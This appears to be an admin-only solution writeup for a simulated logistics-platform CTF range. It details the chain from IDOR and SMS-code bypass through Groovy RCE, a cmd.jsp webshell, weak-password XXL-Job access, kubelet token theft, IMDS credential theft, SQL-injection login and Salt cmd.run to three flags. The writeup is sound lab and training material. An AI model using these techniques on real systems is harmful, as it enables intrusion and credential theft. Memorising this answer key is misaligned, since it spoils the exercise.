# 云原生智慧物流电商中台仿真环境 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`cloud-native` · 来源文件：`docs/chain.md, docs/agent/04-chain.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: docs/chain.md -->

# cloud-native 跨服务 Flag 链与恢复手册

本文是运营/复核用的当前实现链路，不是 `docs/agent/` 阶段摘要的复制。
端点、材料来源、状态变化和负例以 `verify/verify_chain.py` 及各节点服务代码为准；
Flag 值只应从目标上下文取得，本文不转录答案。

## 概述（讲人话）

**一句话：一家物流电商公司的完整内网——公网只有一个入口，里面是 31 个节点、5 个可用区（DMZ/应用/控制面/运维/数据）的企业级拓扑，3 个 Flag 权重 25-25-50。**

- **你是谁**：公网上的一个商家 API 用户，只有 scoped token。
- **入口**：N01（入口清洗）后面的门户/BI/商家接口；其余一切都在内网。
- **终点**：FLAG1 在 K8s 集群 Secret（crown-jewel）里；FLAG2 在终端截屏的水印（ocrText）里；FLAG3 在治理导出解密后的封存记录里。
- **考什么**：不是单点漏洞，是**横向宽度 + 证据汇聚**——内网十几个不同类型的服务都能给你材料，但 Flag 只认"多源证据凑齐"，拿到管理员不等于拿到旗。

## 链路一：渗透逻辑链（讲人话，带具体做法）

1. **先在外网业务面上找"没做权限校验的业务接口"。**
   - `POST /api/gw/auth/token` 用文档化客户端 `merchant-east-demo / merchant-demo-secret-72f0a9` 拿 30 分钟 Bearer（scope `order:read`/`tracking:read`）；
   - `GET /api/gw/order/list?page=1&size=5` 摸分页语义，`GET /api/gw/order/EC20261018000001` + `/tracking` 把主订单/履约/运单/结算全部单号关联起来（后面 FLAG3 全要用）；
   - IDOR：`GET /marketing/api/activity/2024autumn/winners`，从 `staff=true` 的中奖记录里读出**员工手机号**。
2. **手机号 + SMS debug = 不用密码的登录；Groovy = RCE。**
   - `POST /api/auth/sms/send` 提交手机号，响应 `debug` 里的六位十六进制码就是验证码；`POST /api/auth/sms/login` 拿门户 Bearer；
   - `POST /bi/api/report/exec`（`reportId=adhoc`，提交 groovy）验证命令执行；
   - 用同一文件写能力在 BI upload webroot 落 `cmd.jsp`——此后**所有内网 HTTP 都走它**：`$BASE/bi/uploads/cmd.jsp?action=proxy&url=<percent-encoded-内部URL>`（外部身份头和 `X-CN-*` 不透传，这就是"受信代理"）。
3. **立足之后先侦察，不急着打。**
   - 经 WebShell 请求 `n23-switch.ops.svc:8093/scan?cidr=10.20.10.0/24`，从指纹里定位 `10.20.10.12:8082` 的 XXL admin——**Nacos 服务列表里没有 XXL**，不能只靠注册中心发现；
   - `/xxl-job-admin/login` 用弱口令 `admin/123456` 登录；`jobinfo/add` 建 `GLUE_GROOVY` 任务、`jobinfo/trigger` 触发、`joblog/logDetail?id=<logId>` 读真实输出——这就是 N08 执行上下文；
   - 在 N08 读 `${CN_STATE:-/state}/xxl-job/env` 恢复 Nacos 服务账号。
4. **FLAG1 考云原生权限：Pod 里的 token 就是集群身份。**
   - `GET n05-kubelet.app.svc:10250/pods` 定位 `ops/ops-toolbox-0`；
   - `POST /run/ops/ops-toolbox-0/toolbox`，纯文本 body `cat /var/run/secrets/kubernetes.io/serviceaccount/token` → 三段式 SA token；
   - （可选复核：`GET :6443/apis/rbac.authorization.k8s.io/v1/clusterrolebindings` 确认该 SA 绑到 cluster-admin）；
   - `GET :6443/api/v1/namespaces/kube-system/secrets/crown-jewel`，Base64 解码 `data.flag` = FLAG1。注意 `/exec` 不是替代通道（要 WebSocket），用 `/run`。
5. **FLAG2 考证据汇聚 + 二进制逆向，"三门"缺一不可。**
   - Nacos：`POST n06-nacos.app.svc:8848/nacos/v1/auth/users/login` 用 N08 恢复的账号拿 accessToken（`nacos/nacos` 默认账号是负例）；
   - Kafka receipt：在 N08 跑 `python3 /common/zkclient.py n28-zookeeper.app.svc 2181 "get /database/config"` 恢复 kafka admin → 带 Basic `GET n09-kafka.app.svc:8084/topics/fulfillment-ops-sealed` → 响应里 `lastRecord`（admin 账号 + `orderId=EC20261018000001`）和 `sealedReceipt`（两小时有效）都要存；
   - N10 admin：用 `lastRecord` 的 admin 正常登录，或 `<admin_user>'--` 任意密码触发合成 SQLi（SQLi 只换会话角色，不算研究证据）；
   - `GET /marketing/api/v1/agent/download` **同时**带 Bearer + `X-Nacos-Token` + `X-Kafka-Receipt`（N10 实时调 N06 introspect 验 token，缺一类 428）→ 下载 stripped ELF；
   - 跑 `agent --handshake <challenge>`（challenge 来自 `n11:8086/agent/api/v1/handshake`，32 位小写 hex，300 秒有效）：程序从 XOR 混淆字节重建 token，输出 `response=sha256(challenge:token)`；
   - 经 N11 代理 N12 `term-fin-03` 执行命令 + 截屏，FLAG2 在截图的 `ocrText` 水印里。
6. **FLAG3 是终局门禁：五类 receipt 要求你真的把每个域操作一遍。**
   - 云线：GitLab CI/PAT 拿云 key → vault role-bind → N13 super-admin → N21 Salt 配置 + N22 八 minion `cmd.run`/pillar → Salt receipt；
   - 数据线：N31 describeCluster → Dubbo receipt；N06 拿 Mycat 配置 → N24 两 CRM 分片 fan-out 聚合返回 400000 → Mycat receipt；N25-7 root 真读 CN-400000 → shard receipt；
   - 业务线：N10 会话把主订单走完 PAID→ALLOCATED→PICKED→SHIPPED→OUT_FOR_DELIVERY→DELIVERED→SETTLED→ARCHIVED → fulfillment receipt；
   - 终局：Agent token + 五类 receipt → `POST n27 /governance/sealed-export` → CN-400000 的 ENC1 加密行 → Agent key 解密 = FLAG3。普通 SQL 查不出来。
7. **云提权线的入口细节**：N13 ops-console 的 SSRF 面经 SCG 转发可达 IMDS（`http://169.254.169.254`）；IMDS 的 token 头**未强制**（弱配置），v1 明文 GET `/latest/meta-data/iam/security-credentials/cn-lab-ops-role` 直接返回 STS 凭据，`PUT /latest/api/token` 可选。拿到 STS 后走 N13 三通道登录（STS/apiKey/SSO）。

## 链路二：细节链（逐跳技术版）

先看逐跳骨架；正文第 1—7 节（依赖与释放点、访问约定、共享前置、FLAG1—FLAG3、终局门禁）是完整的操作、证据与负例细节：

```text
共享入口：N01
--> 活动中奖 IDOR 员工手机号
--> SMS debug 门户会话
--> BI Groovy RCE
--> N03 持久 WebShell / 受信 HTTP 代理

裸 TCP 立足：N03 WebShell
--> N23 扫描发现 N07
--> XXL GLUE 执行
--> N08 执行上下文与跨域材料

FLAG1：N03 WebShell
--> N05 kubelet /run
--> Pod SA token
--> apiserver 读取 kube-system/crown-jewel
--> Base64 解码
--> FLAG1

FLAG2：N08 材料
--> N06 服务账号 token + N28/N09 Kafka 订单绑定 receipt + N10 admin 会话
--> N10 三门下载原生 Agent
--> ELF 重建 Agent token + N11 新鲜 CN1 response
--> N11 代理 N12 term-fin-03 命令/截屏
--> FLAG2

FLAG3 云与运维线：STS/SSO 低权限身份
--> GitLab CI/PAT/CLOUD_API_KEY
--> vault role-bind
--> N13 super-admin
--> N21 Salt 配置 + N22 八 minion cmd.run/pillar
--> Salt receipt

FLAG3 数据线：N31 describeCluster
--> Dubbo receipt
N06 Mycat 配置 --> N24 两 CRM 分片真实 fan-out 400000 --> Mycat receipt
N25-7 root 实际读取 CN-400000/remark --> shard receipt

FLAG3 业务线：N10 运营会话
--> N04 PAID --> ALLOCATED --> PICKED --> SHIPPED --> OUT_FOR_DELIVERY --> DELIVERED --> SETTLED --> ARCHIVED
--> fulfillment receipt

终局：Agent token + Salt/Dubbo/Mycat/shard/fulfillment 五类 receipt
--> N27 POST /governance/sealed-export
--> CN-400000 ENC1 封存行
--> Agent token 解密
--> FLAG3
```

FLAG1 与 FLAG2 可独立推进；FLAG3 复用的是 Agent token 和五类服务端 receipt，不消费 FLAG1/FLAG2 答案。

## 1. 简要总览：依赖与释放点

| Flag | 必需前提 | 最终服务端释放点 | 不被消耗的依赖 |
|---|---|---|---|
| FLAG1（25） | N03 持久 WebShell 及其受信代理；N05 kubelet `/run` 所得 SA token | N05 模拟 apiserver 的 `kube-system/crown-jewel` Secret，`data.flag` Base64 解码 | 不需要 N08、Agent、FLAG2 或 FLAG3 材料 |
| FLAG2（25） | N08 执行立足点；有效 Nacos token；N09 订单绑定 receipt；N10 admin 会话；原生 Agent 重建的 token 与新鲜 CN1 response | N11 代理到 N12 `term-fin-03` 的 screenshot，Flag 位于 `ocrText` 水印 | FLAG1 不是前提；FLAG2 答案本身不被 FLAG3 消费，但同一个 Agent token 是 FLAG3 前提 |
| FLAG3（50） | Agent token + Salt/Dubbo/Mycat/root-shard/fulfillment 五类签名 receipt | N27 `POST /governance/sealed-export` 返回 CN-400000 的 ENC1 `row.remark`，再用 Agent token 解密 | 不读取 FLAG1/FLAG2 答案；普通 SQL、root 分片 remark、SQLi 会话或任一单证均不能替代门禁 |

三条链共享公网入口和初始立足点，但 FLAG1 与 FLAG2 可独立推进。
FLAG3 是证据汇合链，不是“拿到云管理员就直接读库”的线性提权链。

## 2. 访问约定与统一关联标识

- `$BASE` 指向唯一公网入口 N01。K8s 示例为 `http://127.0.0.1:30080`，
  本地进程示例为 `http://127.0.0.1:18650`；实际以部署 profile 为准。
- 下文 `http://n*-*.svc:port/...` 均为**内部目标 URL**，不是公网直连地址。
  HTTP 研究经 N03：
  `GET|POST $BASE/bi/uploads/cmd.jsp?action=proxy&url=<percent-encoded-internal-url>`。
  原方法、请求体和业务头由代理转发；外部身份头和所有入站 `X-CN-*` 不会透传。
- ZK、Dubbo、MySQL 等裸 TCP 操作从 N08 执行上下文运行 `/common/*client.py`。
  本地模式的内部地址和端口读 `dev/.localstate/ports.json`，不要套用 K8s DNS。
- `receipt` 下文均指服务端签名的 `body.signature` 字符串，不是客户端自填文本。

主订单关联关系必须始终一致：

| 对象 | 当前合成标识 |
|---|---|
| 订单 / 会员 | `EC20261018000001` / `CN-400000` |
| 履约 / 库存 | `FUL20261018000001` / `INV-SHA01-9001` |
| 物流订单 / 运单 | `LG20261018000001` / `WB20261018000001` |
| 配送 / 结算 / 客服 | `DLV20261018000001` / `SET20261018000001` / `CS20261018000001` |
| 活动 / 归档批次 | `CMP-2026-AUTUMN-LOG` / `GOV-2026-W42-LOG-01` |
| Kafka 封存 topic | `fulfillment-ops-sealed` |

## 3. 共享前置：公开业务到受信内网立足点

### 3.1 商家 API 是业务侦察面，不是履约写接口

1. `POST /api/gw/auth/token`，以文档化合成客户端
   `merchant-east-demo` / `merchant-demo-secret-72f0a9` 获取 30 分钟 Bearer token。
   正确 scope 为 `order:read`、`tracking:read`。
2. `GET /api/gw/order/list?page=1&size=5` 确认商家范围、分页与 `hasNext`；
   `GET /api/gw/order/EC20261018000001` 和 `/tracking` 关联第 2 节全部单号。
3. 可用同一演示 secret 登录 `merchant-north-demo`，选取一笔北方商家订单，
   再用华东 token 请求它，应得到 `403 RESOURCE_FORBIDDEN`。

**负例/恢复：** 匿名列表为 `401 AUTH_REQUIRED`，错误 client secret 为
`401 INVALID_CLIENT`，`size=0` 为结构化 400。token 失效就重新认证；商家 token
不能调用 `/internal/fulfillment/*`，也不能代替 N10 admin 会话。

### 3.2 活动 IDOR、SMS debug、BI RCE 与 WebShell

1. 公网请求 `GET /marketing/api/activity/2024autumn/winners`，从 `staff=true`
   的合成中奖记录取得员工手机号。此请求由 N01 直接路由至 N10，并非先经过 N02。
2. `POST /api/auth/sms/send` 提交该手机号，从响应 `debug` 的六位十六进制代码取验证码；
   再 `POST /api/auth/sms/login` 取得门户 Bearer token。
3. 带门户 token 请求 `GET /bi/api/reports`，然后
   `POST /bi/api/report/exec`（`reportId=adhoc`，提交 `groovy`）验证命令执行。
4. 通过同一 Groovy 文件写能力在 BI upload webroot 建立 `cmd.jsp`，验证
   `GET /bi/uploads/cmd.jsp?cmd=id` 和 `?action=proxy&url=...`。
   后续所有 HTTP 内网操作复用该文件。

**证据检查点：** 保存活动 ID、员工记录来源、门户会话、Groovy 输出、WebShell
文件名和一次受信代理响应。不要只保存一张公网 RCE 截图而丢失后续代理入口。

**负例/恢复：** 无门户会话的 BI API 为 401；公网代理只允许私网/集群内部目标和
IMDS 映射。会话丢失可重走 SMS；WebShell 文件或 N03 Pod 被重建时重新建立文件。
初始 RCE 读 `/common/*.py`、`/app/app.py` 和环境也不应出现后续 Flag、Agent token、
final-evidence、shard-root 或私钥材料。

### 3.3 边界证明、通用 HTTP 情报与 IMDS

- 经 WebShell 请求 N02 `http://n02-waf.dmz.svc:81/api/gw/actuator/gateway/routes`，
  正常路径为 **N03 WebShell HMAC → N02 验证 → N02 添加独立 WAF proof → N04**。
- 同一 WebShell 路径请求 N04 `/api/gw/actuator/httptrace`，可获得后续
  SkyWalking/SSO 情报所需的 `sw8` trace 关联值。
- 经 WebShell 或 N04 `/api/gw/forward?url=...` 请求
  `http://169.254.169.254/latest/meta-data/iam/security-credentials/`，再读取返回角色
  同名路径，得到 `[REDACTED_CREDENTIAL]`、`SecretAccessKey`、`Token`。

公网伪造 `X-Real-IP`、`X-Forwarded-For`、`Forwarded`、`X-CN-Internal-*` 或
`X-CN-WAF-Proof` 均不构成身份。公网 actuator 请求为 403；N04 `forward` 对
`example.com` 等非 IMDS 目标为 `403 FORWARD_RESTRICTED`，不是通用 VPC SSRF。

## 4. 共享前置：N08 执行立足点与可复用材料

### 4.1 N23 → N07 → N08

1. 经 WebShell 请求
   `http://n23-switch.ops.svc:8093/scan?cidr=10.20.10.0/24`，从指纹中定位
   `10.20.10.12:8082` 的 XXL admin。Nacos 服务列表不含 XXL，不能只靠注册中心发现它。
2. 对 N07 `/xxl-job-admin/login` 以合成弱口令 `admin/123456` 登录并保存
   `XXLJOBSESSIONID`。
3. 携带该 Cookie 调用 `/xxl-job-admin/jobinfo/add` 创建 `GLUE_GROOVY` 任务，
   `/xxl-job-admin/jobinfo/trigger` 触发，并轮询
   `/xxl-job-admin/joblog/logDetail?id=<logId>` 读取真实执行输出。
4. 在 N08 读取 `${CN_STATE:-/state}/xxl-job/env` 和执行环境，恢复 Nacos 服务账号、
   密码及 XXL token。后续裸 TCP 客户端也在此上下文运行。

N07/N08 会话或任务失效时重新登录、创建并触发任务；不要把 N03 WebShell 的 HTTP
代理误当作裸 TCP 隧道。

### 4.2 N06 配置与实时 token

1. `POST http://n06-nacos.app.svc:8848/nacos/v1/auth/users/login`，使用 N08 恢复的
   服务账号，保存 `accessToken`。
2. 通过 `accessToken` 查询参数或 Bearer 头读取：
   - `/nacos/v1/cs/configs?dataId=mysql-crm.yaml&group=DEFAULT_GROUP`：
     Mycat 账号/密码与 CRM 分片账号；
   - `/nacos/v1/cs/configs?dataId=marketing-ops.yaml&group=DEFAULT_GROUP`：
     非 admin support 账号和 Agent 下载路径；
   - `/nacos/v1/ns/service/list?pageNo=1`：28 个业务服务，用于交叉核对拓扑。
3. N10 下载 Agent 时不是只看这个字符串是否存在，而是携带
   `X-CN-Internal-Service: fulfillment-ops` 调用 N06 `/nacos/v1/auth/introspect`；
   只有 `active=true` 且 scope 含 `service:read` 才通过。

禁用的 `nacos/nacos` 默认账号是负例；匿名配置/服务读取为 403。token 被拒绝时，
从 N08 重新登录 N06，再重试依赖它的操作。

## 5. FLAG1：kubelet、服务账号与皇冠 Secret

### 5.1 实际状态与材料转换

| 步骤 | 端点/操作 | 产生的下一段材料或状态 |
|---|---|---|
| 1 | 经 WebShell `GET http://n05-kubelet.app.svc:10250/pods` | 定位 `ops/ops-toolbox-0`、容器 `toolbox` 及其 SA 挂载 |
| 2 | `POST /run/ops/ops-toolbox-0/toolbox`，纯文本 body 为 `cat /var/run/secrets/kubernetes.io/serviceaccount/token` | kubelet 在目标上下文执行并返回三段式 SA token |
| 3 | 可选复核 `GET http://n05-kubelet.app.svc:6443/apis/rbac.authorization.k8s.io/v1/clusterrolebindings`，头为 `Authorization: Bearer <SA>` | `lab-receiver-admin` 将该 SA 绑定到 `cluster-admin` |
| 4 | `GET /api/v1/namespaces/kube-system/secrets/crown-jewel`，同一 apiserver 与 Bearer SA | 返回目标 Secret；Base64 解码 `data.flag` 得 FLAG1 |

也可先请求 `/api/v1/secrets` 遍历全命名空间，再从响应定位同名 Secret；直接读取
具体 Secret 与遍历均使用同一个 SA 权限上下文。

### 5.2 证据、负例与恢复

- **检查点：** 保存 `/pods` 中 namespace/pod/container/SA 的对应关系、`/run` 输出
  来源、apiserver URL、RBAC 绑定、Secret namespace/name 和解码字段。Flag 判题只认
  该 Secret 上下文。
- **负例：** 无 SA 的 `/api/v1/secrets` 为 401；公网未经受信代理访问 N05 为 403；
  错误 pod 为 404；`/exec` 不是本链替代通道，服务提示需要 WebSocket，应使用 `/run`。
- **恢复：** SA 输出丢失就重新执行 `/run`，不要从 common、生成器或另一节点环境取答案。
  N05 不持有 FLAG2/FLAG3；取得 FLAG1 也不会自动签发任何 final receipt。

## 6. FLAG2：Nacos/Kafka 证据、原生 Agent 与 CN1

### 6.1 ZK → Kafka：同时获得 admin 材料和订单绑定 receipt

1. 在 N08 执行：
   `python3 /common/zkclient.py n28-zookeeper.app.svc 2181 "get /database/config"`，
   从 JSON 恢复 `kafka_admin_user`、`kafka_admin_pass`。
2. 匿名请求 N09 `GET http://n09-kafka.app.svc:8084/topics/fulfillment-ops-sealed`
   应为 401；随后用恢复的管理员账号构造 HTTP Basic 再请求同一路径。
3. 成功响应包含两项不同用途的材料：
   - `lastRecord`（JSON 字符串）：`admin_user`、`admin_password` 和
     `orderId=EC20261018000001`，用于 N10 运营身份；
   - `sealedReceipt`：N09 认证读取后签发，action=`fulfillment-sealed-read`，
     精确绑定 `topic=fulfillment-ops-sealed` 与主订单。

这里的状态转换是“未认证 topic 读取 → Kafka admin 认证读取 → N09 签名”，不是把
`lastRecord` 或 Kafka 密码本身当作 receipt。receipt 默认两小时有效；过期可再次
认证读取同一 topic 获取新 `jti`。

### 6.2 N10：身份、实时内省与 Kafka receipt 三门同时成立

1. 以 N06 `marketing-ops.yaml` 的 support 账号登录
   `POST http://n10-marketing.app.svc:8085/marketing/api/login`，可证明非 admin
   会话下载为 403。
2. 使用 N09 的 `admin_user` 正常登录，或以 `<admin_user>'--` 和任意密码触发当前
   合成 SQLi 登录，获得 `role=admin` 的 Bearer token。SQLi 只改变会话角色，不产生
   Nacos/Kafka 研究证据。
3. `GET /marketing/api/v1/agent/download` 同时携带：
   - `Authorization: Bearer <N10-admin-token>`；
   - `X-Nacos-Token: <N06-accessToken>`；
   - `X-Kafka-Receipt: <N09-sealedReceipt>`。
4. N10 先实时调用 N06 introspection，再本地验证 receipt 的签名、有效期、action、
   topic 和 orderId。全部通过才返回 `application/octet-stream` 的 x86-64 ELF。
   保存文件、字节数和 `sha256sum`，执行 `--version` 应显示 2.1.0、linux/amd64 和
   `CN1-Challenge-SHA256`。

| 负例 | 当前结果 | 恢复 |
|---|---|---|
| support 会话 | 403 | 换用 N09 恢复的管理员身份 |
| admin/SQLi 会话但两类证据都缺 | 428 `RESEARCH_EVIDENCE_REQUIRED` | 补齐 N06 token 与 N09 receipt |
| 仅 Nacos token | 428 | 回读 N09 封存 topic |
| Nacos introspection 失败 | 403 `NACOS_EVIDENCE_INVALID` | 从 N08 重新登录 N06 |
| 伪造、过期、错 topic/order 的 Kafka receipt | 403 `KAFKA_EVIDENCE_INVALID` | 用 ZK 管理员材料重新认证读取 N09 |
| N11 `/agent/download/...` | 403 | Agent 只从 N10 下载 |

### 6.3 原生密钥重建、CN1 与终端释放

1. 经代理 `GET http://n11-agentctl.app.svc:8086/agent/api/v1/handshake`，取得
   32 位小写十六进制 challenge；N11 内存中保存 300 秒。
2. 运行下载的 ELF：`agent --handshake <challenge>`。程序从 XOR 字节重建 token，
   并输出 `response=sha256(challenge + ":" + token)`。完整 token 不应能从普通
   `strings` 输出直接找到。
3. 后续 N11 请求同时携带：
   `X-Agent-Token`、`X-Agent-Challenge`、`X-Agent-Response`。
4. `GET /agent/api/v1/terminals` 应列出 6 个终端；
   `POST /agent/api/v1/terminals/term-fin-03/command`（JSON `{"cmd":"id"}`）
   验证管控；`GET /agent/api/v1/terminals/term-fin-03/screenshot` 获取 PNG 和
   `ocrText`，FLAG2 只从该终端水印上下文提取。

N11 验证三元组后，代理到 N12 时只注入 Agent token；N12 再验证 token 并执行命令或
返回截屏。CN1 response 不是 N12 的长期会话，也不应跨 challenge 重放。

**FLAG2 检查点：** N06 introspection 路径、N09 topic/order/receipt、N10 会话角色、
ELF 摘要、`challenge/response` 配对、终端 ID、命令输出和 screenshot/OCR。
缺 token/challenge/response 或错误 response 均为 401。challenge 过期或 N11 重启后，
重新握手并用 Agent 计算新 response；N10 会话失效则重新登录，N09/N06 证据分别续取。

## 7. FLAG3：五类 receipt、持久履约与治理导出

FLAG3 可分成六个相互独立取证工作流，最后在 N27 汇合。除了履约必须按状态机顺序，
Salt、Dubbo、Mycat、root-shard 的先后可调整；最终提交时所有 receipt 必须仍在有效期内。

### 7.1 工作流 A：云低权限 → GitLab 云 key → vault → super-admin → Salt

1. 使用第 3.3 节 STS 三元组调用 N13 `POST /api/v1/login`，得到 `ops-viewer`
   console token。它提供低权限会话，不会直接打开 vault 或 Salt。
2. 经代理读取 N30 `GET /api/v4/projects/1/jobs/902/trace`，从公开 CI trace 恢复
   `glpat-...` PAT；再携带 `PRIVATE-TOKEN: <PAT>` 请求
   `GET /api/v4/projects/2/variables`，取 `CLOUD_API_KEY`。
3. 以 `{"apiKey":...}` 登录 N13，得到独立 `cloud-api` token；
   `GET /api/v1/resources` 中 `type=secrets-vault` 的 `content` 此时才包含
   `roleBindToken`。低权限会话看到的是 redacted 内容。
4. 对低权限 console token 调用 `POST /api/v1/iam/roles/bind`，body 为
   `{"role":"super-admin","username":"me"}`，并添加 `X-Bind-Token`。
   成功后**同一个 console token 的服务端角色被改为 super-admin**。
5. 携带该 token 请求 N21 `GET /v2/keys/conf/salt/eapi`。N21 实时调用 N13
   `/api/v1/whoami`，只有 `super-admin` 或 `ops-admin` 可读取 Salt user/password。
6. N22 `POST /login` 使用 `username/password/eauth=pam` 获取 Salt token，之后所有请求
   携带 `X-Auth-Token` 并保持同一登录会话：
   - `POST /`：`grains.items`，确认 8 minion；
   - `POST /`：`cmd.run`，`tgt=*`、非空 `arg=id`，8 个返回均应有真实 `uid=`；
   - `POST /`：`pillar.items`，`tgt=*`，读取 `mysql.root_user/root_pass`。

`cmd.run` 与 `pillar.items` 都覆盖 8 minion 后，后完成的响应才附
`researchReceipt`：action=`salt-research-complete`，claims 为 `minions=8`、
`pillar=mysql`。仅 grains、仅批量或仅 pillar 不够。pillar 明示 Agent 凭据来源是
native handshake，不含 Agent token。

**SSO 辅助路径：** 从 N04 httptrace 提取 `sw8`，查询 N15 `/api/trace?traceId=...`，
在 Keycloak span 恢复 `session.id` 与 `user.agent`；以 `loginType=sso`、
`ssoCookie/userAgent` 登录 N13 得到另一个 ops-viewer。该路径可用于低权限负例，
但不能替代 GitLab `CLOUD_API_KEY` 或 vault `X-Bind-Token`。

### 7.2 工作流 B：Dubbo 拓扑 receipt

在 N08 执行：

```text
python3 /common/dubboclient.py n31-dubbo.app.svc 20880 \
  "invoke com.lab.ops.InternalAdminService.describeCluster()"
```

返回 `LOG_OMS`、`OMS_FULL`、`EC_ORDER`、`CRM_MEMBER` 四个逻辑集群和 N25-0..7
八个分片，同时返回 `researchReceipt`：action=`database-topology-read`，
`clusters=4`、`shards=8`。该 receipt 证明调用了拓扑接口，不证明八分片均已连接；
实际 CRM fan-out 由 Mycat 工作流单独证明。拓扑只指向 Nacos 获取 Mycat 密码，不直接
泄漏该密码。

### 7.3 工作流 C：Mycat 真实 CRM fan-out receipt

在 N08 用 `/common/mysqlclient.py`、N06 `mysql-crm.yaml` 的 Mycat 凭据连接
`n24-mycat.data.svc:8066`：

1. `SELECT research_receipt()`：完成扫描前返回 `member fan-out research incomplete`。
2. `SELECT COUNT(*) FROM CRM_MEMBER.member`：N24 对 N25-6 和 N25-7 发起真实 MySQL
   查询并求和，两个 200000 行分片合并为 `400000`；只有该完整结果才设置进程内扫描状态。
3. 再执行 `SELECT research_receipt()`，取结果第一行第一列：
   action=`mycat-member-scan`，`rows=400000`。

其他逻辑库查询、只连接 Mycat、直接声明 400000 均不设置此状态。N24 进程重启会清除
内存状态，需要重做 COUNT fan-out 后再签 receipt。

### 7.4 工作流 D：root 分片实际披露 receipt

在 N08 用 Salt pillar 的 root 凭据连接 `n25-mysql-7.data.svc:3313`：

1. `SELECT research_receipt()`：实际读取前返回 `sealed row research incomplete`。
2. `SELECT member_id,remark FROM member WHERE member_id='CN-400000'`：
   只有 **root 身份 + CRM 分片 + 返回 CN-400000 + 选择 remark 列** 才设置读取状态。
   返回 remark 是 `GOVERNANCE-SEALED` 提示，不是 FLAG3。
3. 再执行 `SELECT research_receipt()`，取得 action=`sealed-record-read`，
   claims 为 `memberId=CN-400000`、`principal=root`。

普通 CRM 账号、只 SELECT member_id、COUNT 或读取其他分片均不满足条件。N25-7
进程重启后需重新读取目标行再签 receipt。

### 7.5 工作流 E：N10 → N04 的七步持久履约 receipt

N10 admin 通过 `X-CN-Business-Service/Auth` HMAC 调用 N04
`/internal/fulfillment/orders/*`；N04 独占 `/state/logistics-commerce.json` 写模型。
运营入口为：

```text
GET  /marketing/api/ops/orders/EC20261018000001
POST /marketing/api/ops/orders/EC20261018000001/transitions
Authorization: Bearer <N10-admin-token>
Idempotency-Key: <至少 8 字符且每次新迁移唯一>
{"to":"<下一状态>","expectedVersion":<刚读取版本>,"reason":"<至少 4 字符业务原因>"}
```

先 GET 当前 `order.status/version`，从当前位置继续，不能假设仍是 PAID：

| OMS 迁移 | 同事务记录中的跨域变化 |
|---|---|
| PAID → ALLOCATED | 履约 `RESERVED`，生成 reservationId；库存 available-1、locked=1 |
| ALLOCATED → PICKED | WMS 履约 `PICKED`；locked=0、allocated=1；TMS `TENDERED` |
| PICKED → SHIPPED | 履约 `HANDED_TO_TMS`；TMS `IN_TRANSIT` 并追加分拨扫描 |
| SHIPPED → OUT_FOR_DELIVERY | TMS `ARRIVED_DESTINATION`；配送 `OUT_FOR_DELIVERY`、attempts=1 |
| OUT_FOR_DELIVERY → DELIVERED | 配送 `SIGNED/signedAt`；TMS `DELIVERED`；履约 `COMPLETED`；结算 `CLEARING` 并填金额 |
| DELIVERED → SETTLED | 结算 `SETTLED/settledAt`；客服 `CLOSED` |
| SETTLED → ARCHIVED | 治理写入 `GOV-2026-W42-LOG-01/archivedAt`；客服记录归档处置 |

每次成功迁移使 version+1、store revision+1，追加一个审计事件，并以
`Idempotency-Key` 记录 orderId/target/eventId 后原子替换 JSON 文件。
最终 `ARCHIVED` 响应由 N10 签发 `fulfillmentReceipt`，精确绑定主订单、
`WB20261018000001`、`SET20261018000001` 和归档批次。

若启动时已经 ARCHIVED，使用 N10 admin 会话 GET 该订单即可按当前持久状态重新签发
同 claims、新 `jti` 的 receipt，无需也不能继续向后迁移。

**业务负例与恢复：**

- 跳级为 409 `ILLEGAL_STATE_TRANSITION`；旧 version 为 409 `VERSION_CONFLICT`；
  短/缺幂等键为 400，短原因或非法目标为 422。
- 同一幂等键、同一订单和目标的 uncertain retry 返回当前记录且不重复审计；
  同键换目标为 409 `IDEMPOTENCY_CONFLICT`。迁移已成功却因新键重复同一目标时，
  不要强推状态，重新 GET version 后继续下一状态。
- N04 同 Pod 进程重启读取 emptyDir 状态；删除/重建 Pod 会重置为 PAID，需要重新
  顺序履约并更新后续 receipt。

### 7.6 N27 最终门禁、ENC1 解密与审计

先确认普通 ClickHouse 查询不绕门禁：
`GET http://n27-clickhouse.data.svc:8123/?query=SELECT...FROM member_all...`
即使谓词指定 CN-400000，普通行扫描也只覆盖 CN-000001..CN-399999。

然后 `POST /governance/sealed-export`，JSON 字段名必须为：

```json
{
  "agentToken": "<native-agent-token>",
  "saltReceipt": "<salt-research-complete>",
  "dubboReceipt": "<database-topology-read>",
  "mycatReceipt": "<mycat-member-scan>",
  "shardReceipt": "<sealed-record-read>",
  "fulfillmentReceipt": "<fulfillment-archive>"
}
```

N27 先比较 Agent key，再逐项验证 HMAC、exp、action 和精确 claims；fulfillment
还验证订单/运单/结算/归档批次。通过后返回 `data.row.member_id=CN-400000`、
`data.row.remark=ENC1:<hex>`、`exportId` 和 `evidenceAudit`。audit 保存五类 receipt
的 `jti`、orderId 和 memberId；Agent key 本身不是 receipt。

使用 Agent token 解密（计数器从 0 开始）：

```python
import hashlib

def enc1_decrypt(blob, key):
    data = bytes.fromhex(blob.removeprefix("ENC1:"))
    stream = b""
    counter = 0
    while len(stream) < len(data):
        stream += hashlib.sha256(f"pii:{key}:{counter}".encode()).digest()
        counter += 1
    return bytes(a ^ b for a, b in zip(data, stream)).decode()

plaintext = enc1_decrypt(row["remark"], agent_token)
```

正确明文同时含 FLAG3、主订单和 `WB20261018000001` 审计上下文；错误 key 得到乱码，
不是部分正确结果。有效 receipt 可重复使用，N27 不为 receipt 做一次性消费；再次
导出会产生新的 exportId/audit。

## 8. 终局负例、证据续期与总检查点

| 情况 | N27 结果/正确恢复 |
|---|---|
| 请求体为空，或缺任一 receipt 字段 | 428；只补实际缺失的服务端证据 |
| Agent token 错误 | 403 `AGENT_KEY_INVALID`；重新运行/分析同一 N10 原生 Agent |
| receipt 伪造、过期、action/claim 不符 | 403 `FINAL_EVIDENCE_INVALID`；回签发服务重做对应操作 |
| 仅 Salt 批量、无 pillar | 无有效 Salt receipt；同一 Salt token 补 `pillar.items`，或新会话重做两项 |
| Dubbo receipt 代替 Mycat/root | 无效；分别完成真实 fan-out 与 root 目标行读取 |
| 只有 root 分片 remark 或普通 ClickHouse SQL | 不释放 FLAG3；回 N27 证据门禁 |
| 未归档订单或伪造 fulfillment claims | 无效；从 N04 当前 version 顺序完成七步，或读取已 ARCHIVED 订单续签 |

